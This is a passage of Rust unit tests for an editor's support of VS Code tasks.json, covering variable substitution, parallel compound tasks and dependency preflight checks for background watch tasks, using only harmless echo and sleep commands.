    let vscode = tmp.path().join(".vscode");
    std::fs::create_dir(&vscode).unwrap();
    std::fs::create_dir(tmp.path().join("src")).unwrap();
    let file = tmp.path().join("src/app.py");
    std::fs::write(&file, "line1\nline2\nhello world\n").unwrap();
    std::fs::write(
        vscode.join("tasks.json"),
        r#"{
          "version": "2.0.0",
          "tasks": [
            { "label": "vars", "type": "shell", "command": "echo",
              "args": ["${relativeFile}", "${lineNumber}", "${selectedText}"] },
            { "label": "lint", "type": "shell", "command": "echo lint" },
            { "label": "test", "type": "shell", "command": "echo test" },
            { "label": "all", "dependsOn": ["lint", "test"], "dependsOrder": "parallel" }
          ]
        }"#,
    )
    .unwrap();

    let mut app = App::new(tmp.path().to_path_buf()).unwrap();
    assert!(app.open_file_at_launch(&file));
    app.editor.cursor_row = 2;
    app.editor.cursor_col = 5;
    app.editor.selection = Some(crate::widgets::editor::EditorSelection {
        anchor: (2, 0),
        head: (2, 5),
    });
    let tasks = crate::tasks::discover_tasks(tmp.path());
    let vars = tasks.iter().find(|t| t.label == "vars").unwrap();
    let line = app.task_command_line(vars).unwrap();
    assert_eq!(line, "echo src/app.py 3 hello");

    let all = tasks.iter().find(|t| t.label == "all").unwrap().clone();
    assert!(app.run_project_task(all).is_some());
    let lint_uid = app
        .terminals
        .iter()
        .find(|t| t.label() == "Task: lint")
        .expect("lint started immediately in parallel")
        .uid();
    let test_uid = app
        .terminals
        .iter()
        .find(|t| t.label() == "Task: test")
        .expect("test started immediately in parallel")
        .uid();
    assert!(
        !app.terminals.iter().any(|t| t.label() == "Task: all"),
        "compound-only task must not open an empty pane"
    );
    app.terminals
        .iter()
        .find(|t| t.uid() == lint_uid)
        .unwrap()
        .finish_command_with_output_for_test(
            "echo lint",
            "ok\n",
            Some(0),
            std::time::Duration::from_millis(20),
            true,
        );
    app.drain_terminal_bells();
    assert_ne!(
        app.status, "all finished",
        "compound waits until test also finishes"
    );
    app.terminals
        .iter()
        .find(|t| t.uid() == test_uid)
        .unwrap()
        .finish_command_with_output_for_test(
            "echo test",
            "ok\n",
            Some(0),
            std::time::Duration::from_millis(20),
            true,
        );
    app.drain_terminal_bells();
    assert_eq!(app.status, "all finished");
    assert!(!app.terminals.iter().any(|t| t.label() == "Task: all"));
}

/// Validate all commands before opening a pane and wait for an actual
/// watch cycle. A failed build, missing matcher or closed pane blocks the
/// dependent task.
#[test]
fn task_dependencies_preflight_watch_readiness_and_aborts() {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().canonicalize().unwrap();
    std::fs::create_dir(root.join(".vscode")).unwrap();
    std::fs::write(
        root.join(".vscode/tasks.json"),
        r#"{"tasks":[
        {"label":"watch","isBackground":true,"problemMatcher":"$tsc-watch","command":"sleep 5"},
        {"label":"serve","dependsOn":"watch","command":"echo serve"},
        {"label":"broken","dependsOn":"watch","command":"echo ${oops}"},
        {"label":"untracked","isBackground":true,"command":"sleep 5"},
        {"label":"unknown","dependsOn":"untracked","command":"echo start"}
    ]}"#,
    )
    .unwrap();
    let tasks = crate::tasks::discover_tasks(&root);
    let find = |name: &str| tasks.iter().find(|t| t.label == name).unwrap().clone();
    let mut app = App::new(root).unwrap();
    for (name, reason) in [("broken", "${oops}"), ("unknown", "matcher")] {
        assert!(app.run_project_task(find(name)).is_none());
        assert!(app.status.contains(reason), "{}", app.status);
        assert!(app.pending_task_chains.is_empty());
        assert!(
            !app.terminals
                .iter()
                .any(|t| t.label().starts_with("Task: "))
        );
    }
    let pane = app.run_project_task(find("serve")).unwrap();
    assert!(!app.settle_task_chains(&[], &[(pane + 1, 0)], &[]));
    assert!(app.settle_task_chains(&[], &[(pane, 1)], &[]));
    assert!(app.status.contains("1 build error"), "{}", app.status);
    assert!(!app.terminals.iter().any(|t| t.label() == "Task: serve"));

    let pane = app.run_project_task(find("serve")).unwrap();
    assert!(app.settle_task_chains(&[], &[], &[(pane, Some(0))]));
    assert!(app.status.contains("first build"), "{}", app.status);
    assert!(!app.terminals.iter().any(|t| t.label() == "Task: serve"));

    let pane = app.run_project_task(find("serve")).unwrap();
    assert!(app.settle_task_chains(&[], &[(pane, 0)], &[]));
    assert!(app.terminals.iter().any(|t| t.label() == "Task: serve"));
    assert!(app.pending_task_chains.is_empty());
}
